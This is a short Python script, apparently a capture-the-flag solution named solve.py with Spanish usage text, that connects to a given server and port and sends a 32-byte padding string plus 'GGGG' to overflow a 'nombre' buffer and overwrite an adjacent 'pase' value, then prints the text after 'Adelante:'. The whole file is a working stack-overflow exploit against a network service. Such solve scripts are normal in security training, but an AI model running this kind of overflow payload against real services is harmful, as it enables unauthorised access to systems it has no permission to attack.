#!/usr/bin/env python3
"""Uso: python3 solve.py servidor:puerto"""
import re
import socket
import sys

host, port = sys.argv[1].rsplit(":", 1)
with socket.create_connection((host, int(port)), timeout=15) as s:
    # 32 bytes fill "nombre"; the next four ("GGGG" = 0x47474747) land on "pase".
    s.sendall(b"A" * 32 + b"GGGG\n")
    answer = b""
    while chunk := s.recv(4096):
        answer += chunk
print(re.search(r"Adelante: (.+)", answer.decode())[1].strip())
